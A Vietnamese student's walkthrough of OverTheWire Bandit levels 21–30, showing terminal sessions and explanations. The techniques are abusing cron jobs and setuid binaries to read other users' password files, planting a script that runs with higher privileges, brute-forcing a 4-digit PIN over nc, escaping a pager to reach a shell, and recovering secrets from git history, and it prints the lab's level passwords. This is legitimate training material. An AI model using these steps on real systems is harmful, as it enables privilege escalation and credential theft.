# Đinh Tuấn Phúc

## Lv 21:

```bash
bandit21@bandit:~$ cd /etc/cron.d
bandit21@bandit:/etc/cron.d$ ls -l
total 36
-r--r----- 1 root root   47 Oct 25 13:37 behemoth4_cleanup
-rw-r--r-- 1 root root  127 Oct 26 15:51 clean_tmp
-rw-r--r-- 1 root root  120 Oct 25 13:37 cronjob_bandit22
-rw-r--r-- 1 root root  122 Oct 25 13:37 cronjob_bandit23
-rw-r--r-- 1 root root  120 Oct 25 13:37 cronjob_bandit24
-rw-r--r-- 1 root root  188 Feb 13  2026 e2scrub_all
-r--r----- 1 root root   48 Oct 25 13:39 leviathan5_cleanup
-rw------- 1 root root  138 Oct 25 13:39 manpage3_resetpw_job
-rwx------ 1 root root   52 Oct 25 13:41 otw-tmp-dir
bandit21@bandit:/etc/cron.d$ cat ./cronjob_bandit22
@reboot bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
* * * * * bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
bandit21@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit22.sh
#!/bin/bash
chmod 644 /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
cat /etc/bandit_pass/bandit22 > /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
bandit21@bandit:/etc/cron.d$ cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
RYVux2rHEm9tiXHmLFzuR7Vhx6AZQMEz
```

* Em hiểu: cron là 1 dịch vụ chạy ngầm của linux tự động chạy những chương trình đã được hẹn trước ở thời điểm được set. Các file trong /etc/cron.d là file cấu hình lịch chạy, ghi rõ về thời điểm chạy và chạy bằng quyền user nào, chạy lệnh script nào. Ở bài này e đi vào thư mục cron.d và đọc file cronjob_bandit22 nhận thấy rằng thời điểm ***** là mỗi phút sẽ chạy 1 lần vì kí tự * là kí tự đặc biệt thỏa mãn tất cả giá trị( phút,giờ,ngày,tháng,thứ trong tuần). với người sở hữu là bandit22. file script. Em đọc file script đó và nhận thấy script đã đổi quyền cho thư mục 644 nghĩa là người dùng có thể đọc được ở thư mục tạm /tmp/... và chuyển output của dòng cat ... sang thư mục /tmp/... nên e đọc sang thư mục /tmp/ và lấy được kết quả.

## Lv 22:
``` bash
bandit22@bandit:/etc/cron.d$ cat ./cronjob_bandit23
@reboot bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
* * * * * bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
bandit22@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit23.sh
#!/bin/bash

myname=$(whoami)
mytarget=$(echo I am user $myname | md5sum | cut -d ' ' -f 1)

echo "Copying passwordfile /etc/bandit_pass/$myname to /tmp/$mytarget"

cat /etc/bandit_pass/$myname > /tmp/$mytarget
bandit22@bandit:/etc/cron.d$ echo I am user bandit23 | md5sum | cut -d ' ' -f 1
8ca319486bfbbc3663ea0fbe81326349
bandit22@bandit:/etc/cron.d$ cat /tmp/8ca319486bfbbc3663ea0fbe81326349
gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw
```
* Em hiểu: Khi em đọc file script lv 23 e thấy rằng nó gán kết quả whoami cho myname, vì file chạy dưới owner bandit23 nên myname sẽ là bandit23. mytarget gán với kết quả của dòng echo... và lệnh cat /etc/bandit... chuyển output sang cho /tmp/target. Nên e sử dụng echo I am... để lấy được mã hex sau khi chuẩn hóa( lấy trường 1 sau khi cắt dựa vào khoảng trắng và chỉ lấy trường 1) để có được thư mục /tmp/mytarget. Cuối cùng em đọc thư mục đó để lấy mật khẩu cho lv tiếp theo. 

## Lv 23:
``` bash
bandit23@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit24.sh
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
donebandit23@bandit:/etc/cron.d$ mkdir /tmp/phuc
bandit23@bandit:/etc/cron.d$ cd /tmp/phuc
nano myscript.sh
#!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/pass24
bandit23@bandit:/tmp/phuc$ chmod +x myscript.sh
bandit23@bandit:/tmp/phuc$ cp myscript.sh /var/spool/bandit24/foo
bandit23@bandit:/tmp/phuc$ cat /tmp/pass24
hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv
```
* Em hiểu: Khi đọc script em hiểu rằng script này sẽ duyệt tất cả các file/ thư mục trong thư mục /var/spool/bandit24/foo vì file này thực thi dưới quyền bandit24 nên lệnh whoami sẽ trả ra bandit24. Khi duyệt nếu file/ thư mục đó k phải file ẩn thì lấy owner= tên ng sở hữu của file đó, nếu là bandit23 và file đó là 1 file thì thực thi file đang duyệt, sau đó sẽ xóa đi. Nên e tạo 1 thư mục tạm để viết 1 file script, vì file sẽ được thực hiện dưới quyền của bandit24 nên sẽ có quyền đọc mk ở /etc/bandit_pass/bandit24 nhưng sẽ bị xóa sau khi thực hiện xong nên e đọc lấy output lệnh cat chuyển sang thư mục tạm để lưu kết quả sau đó e sẽ đọc thư mục tạm đó lấy ra mật khẩu cho lv24.

# Lv 24:
```bash

bandit24@bandit:~$ mkdir /tmp/phuc  
bandit24@bandit:~$ cd /tmp/phuc
bandit24@bandit:/tmp/phuc$ nano myscript.sh

#!/bin/bash
for i in {1..10000}; do
printf "hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv %04d\n" "$i"
done | nc localhost 30002 | grep "password"

The password of user bandit25 is SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P
```
* Em hieu:  Bài yêu cầu 1 dịch vụ ngầm đang lắng nghe ở cổng 30002 và chỉ trả ra password nếu nhập đúng mk lv24 + 1 pincode 4 chữ số. Nên em viết 1 script chạy tự động với vòng for từ 1 đến 10000 kết hợp việc nhập mk lv24 + con số với định dạng %04d\n để chắc chắn số i sẽ là số có 4 chữ số và sau mỗi lần nhập sẽ xuống dòng. Kết hợp pipe để lấy nguyên ouput của vòng for này chuyển sang cho lệnh nc để nhập vào và e kết hợp thêm grep để tìm kiếm dòng mật khẩu đúng nhanh hơn.

## Lv 25:
``` bash

bandit25@bandit:~$ ls
bandit26.sshkey

scp -P 2220 bandit25@bandit.labs.overthewire.org:/home/bandit25/bandit26.sshkey C:\Users\admin\Downloads\bandit26.sshkey
ssh -i C:\Users\admin\Downloads\bandit26.sshkey bandit26@bandit.labs.overthewire.org -p 2220

Connection to bandit.labs.overthewire.org closed.

bandit25@bandit:~$ grep bandit26 /etc/passwd
bandit26:x:11026:11026:bandit level 26:/home/bandit26:/usr/bin/showtext
bandit25@bandit:~$ cat /usr/bin/showtext
#!/bin/sh

export TERM=linux

exec more ~/text.txt
exit 0
```

* Em hieu:  Ở đây em ls thấy file sshkey nên e tải sshkey về máy và đăng nhập vào lv26 thì bị logout lập tức. Em kiểm tra /etc/passwd để kiểm tra mọi user trên máy và dùng grep để xem user 26 thôi thì ở đây thấy phần shell không phải là bin/bash/ mà showtext. Đọc script ở đây e thấy sử dụng lệnh more dẫn đến 1 trình text. Nên khi đăng nhập e dùng flag v để hiện lên trình soạn văn bản. E set shell=bin/bash và đăng nhập qua shell đó để vào. 

## Lv 26:
``` bash

bandit26@bandit:~$ ls
bandit27-do  text.txt
bandit26@bandit:~$ file bandit27-do
bandit27-do: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=55720343cddb2e256343bc366b061e1a71764f51, for GNU/Linux 3.2.0, not stripped

bandit26@bandit:~$ find / -user bandit27 2>/dev/null
/etc/bandit_pass/bandit27
/home/bandit26/bandit27-do

bandit26@bandit:~$ ./bandit27-do cat /etc/bandit_pass/bandit27
STJLJBRRphMxKB392CT4iOr5CbzPU9ER
```

* Em hieu: Ở lv 27, e ls ra thì thấy có file bandit27-do là 1 file setuid, e tìm các file có user là bandit27 và thấy có file password. E dùng bandit27-do để được đọc file password bằng quyền của owner bandit27 và lấy được pass

## Lv 27:
``` bash

it clone ssh://bandit27-git@bandit.labs.overthewire.org:2220/home/bandit27-git/repo
Cloning into 'repo'...
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|


                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit27-git@bandit.labs.overthewire.org's password:
remote: Enumerating objects: 3, done.
remote: Counting objects: 100% (3/3), done.
remote: Compressing objects: 100% (2/2), done.
remote: Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (3/3), done.
PS C:\Users\admin> cd repo
PS C:\Users\admin\repo> ls


    Directory: C:\Users\admin\repo


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/25/2026   5:15 PM             69 README


PS C:\Users\admin\repo> cat README
The password to the next level is: y8Yd2ssKcpHpud7UvOSOxwamRMzIGIeQ

```

* Em hieu: ở lv này đơn giản là clone file trên git về thư mục repo sau đó  e vào thư mục repo để đọc và lấy mật khẩu của lv tiếp theo.

## Lv 28:
``` bash
PS C:\Users\admin\repo> git clone ssh://bandit28-git@bandit.labs.overthewire.org:2220/home/bandit28-git/repo repo28
Cloning into 'repo28'...
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|


                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit28-git@bandit.labs.overthewire.org's password:
remote: Enumerating objects: 9, done.
remote: Counting objects: 100% (9/9), done.
remote: Compressing objects: 100% (6/6), done.
Receiving objects: 100% (9/9), done.
remote: Total 9 (delta 2), reused 0 (delta 0), pack-reused 0 (from 0)
Resolving deltas: 100% (2/2), done.
PS C:\Users\admin\repo> cd repo28
PS C:\Users\admin\repo\repo28> ls


    Directory: C:\Users\admin\repo\repo28


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/25/2026   5:27 PM            119 README.md


PS C:\Users\admin\repo\repo28> cat README.md
# Bandit Notes
Some notes for level29 of bandit.

## credentials

- username: bandit29
- password: xxxxxxxxxx

PS C:\Users\admin\repo\repo28> git log -p
commit eaed9252bd8c2784382d3499ea2167277fc17472 (HEAD -> master, origin/master, origin/HEAD)
Author: Morla Porla <morla@overthewire.org>
Date:   Sun Oct 25 13:37:26 2026 +0000

    fix info leak

diff --git a/README.md b/README.md
index 42331d9..5c6457b 100644
--- a/README.md
+++ b/README.md
@@ -4,5 +4,5 @@ Some notes for level29 of bandit.
 ## credentials

 - username: bandit29
-- password: Em7eGtqaMySwNFjCpwzzHhLhospOcdt0
+- password: xxxxxxxxxx


commit 26663cf19bf4014c5f9dc845b9e8feef90a84660
Author: Morla Porla <morla@overthewire.org>
Date:   Sun Oct 25 13:37:26 2026 +0000

    add missing data

diff --git a/README.md b/README.md
index 7ba2d2f..42331d9 100644
--- a/README.md
+++ b/README.md
@@ -4,5 +4,5 @@ Some notes for level29 of bandit.

```

* Em hieu:  Ở lv này tương tự lv27 nhưng khi đọc file readme thì thấy password đã bị che.  Nên e đọc lịch sử commit qua git log và thấy được mk của lv29

## Lv 29:
``` bash
S C:\Users\admin> git clone ssh://bandit29-git@bandit.labs.overthewire.org:2220/home/bandit29-git/repo repo29
Cloning into 'repo29'...
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|


                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit29-git@bandit.labs.overthewire.org's password:
Permission denied, please try again.
bandit29-git@bandit.labs.overthewire.org's password:
remote: Enumerating objects: 16, done.
remote: Counting objects: 100% (16/16), done.
remote: Compressing objects: 100% (11/11), done.
remote: Total 16 (delta 2), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (16/16), done.
Resolving deltas: 100% (2/2), done.

PS C:\Users\admin\repo> cd $HOME\repo29
PS C:\Users\admin\repo29> ls


    Directory: C:\Users\admin\repo29


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/25/2026   5:35 PM            139 README.md


PS C:\Users\admin\repo29> cat README.md
# Bandit Notes
Some notes for bandit30 of bandit.

## credentials

- username: bandit30
- password: <no passwords in production!>

PS C:\Users\admin\repo29> git branh -a
git: 'branh' is not a git command. See 'git --help'.

The most similar command is
        branch
PS C:\Users\admin\repo29> git branch -a
* master
  remotes/origin/HEAD -> origin/master
  remotes/origin/dev
  remotes/origin/master
  remotes/origin/sploits-dev
PS C:\Users\admin\repo29> git checkout dev
branch 'dev' set up to track 'origin/dev'.
Switched to a new branch 'dev'
PS C:\Users\admin\repo29> ls


    Directory: C:\Users\admin\repo29


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----        12/25/2026   5:39 PM                code
-a----        12/25/2026   5:39 PM            142 README.md

PS C:\Users\admin\repo29> cat README.md
# Bandit Notes
Some notes for bandit30 of bandit.

## credentials

- username: bandit30
- password: jq9Dfg2rXsfYsWMgFuKlXhphjdH7USgX

```

* Em hieu: Lv 29 tuoưng tự 2 lv kia nhưng ở đây có no password in this production nên e thử qua các branch khác tìm và ở đây là qua branch dev và có password 

## Lv 30:
``` bash


PS C:\Users\admin> git clone ssh://bandit30-git@bandit.labs.overthewire.org:2220/home/bandit30-git/repo repo30
Cloning into 'repo30'...
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|


                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit30-git@bandit.labs.overthewire.org's password:
remote: Enumerating objects: 4, done.
remote: Counting objects: 100% (4/4), done.
remote: Total 4 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (4/4), done.
PS C:\Users\admin> cd $HOME/repo30
PS C:\Users\admin\repo30> ls


    Directory: C:\Users\admin\repo30


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/25/2026   7:34 PM             31 README.md


PS C:\Users\admin\repo30> cat README.md
just an epmty file... muahaha
PS C:\Users\admin\repo30> git tag
secret
PS C:\Users\admin\repo30> git show secret
82NkymblpGBYmIXG6ZQ8YldBYstHpfUf
PS C:\Users\admin\repo30>
```

* Em hieu: ở lv này thì file readme chỉ là file rỗng, nên e kiểm tra tag và nhận được mật khẩu lv30.

## setuid bit la gi 
* Là 1 quyền đặc biệt ở file thực thi, ai chạy file đó sẽ chạy với quyền của owner ví dụ lv 27

## Cac shell pho bien
*  Các shell phổ biến là bash( phổ biến nhất là nhiều bản Linux); sh: shell chuẩn POSIX, hay dùng cho script chạy được ở nhiều nơi; dash: Nhỏ, nhanh gọn, ít tính năng, chủ yếu để chạy script; zsh: Gợi ý và tự hoàn thành mạnh, tùy biến nhiều

## /dev/null
* /dev/null là thiết bị ảo do kernel cung cấp, khi ghi vào nó thì chương trình sẽ bị mất hoàn toàn, lệnh ghi thàn hcoong nhưng ko có gì được ghi lại

## Ly do cronjob va setuid bit la diem yeu
* setuid và cronjob là điểm yếu của hệ thống vì nó cho phép chạy file bằng quyền của người khác khiến người thấp quyền có thể sử dụng file mà phải có quyền cao hơn

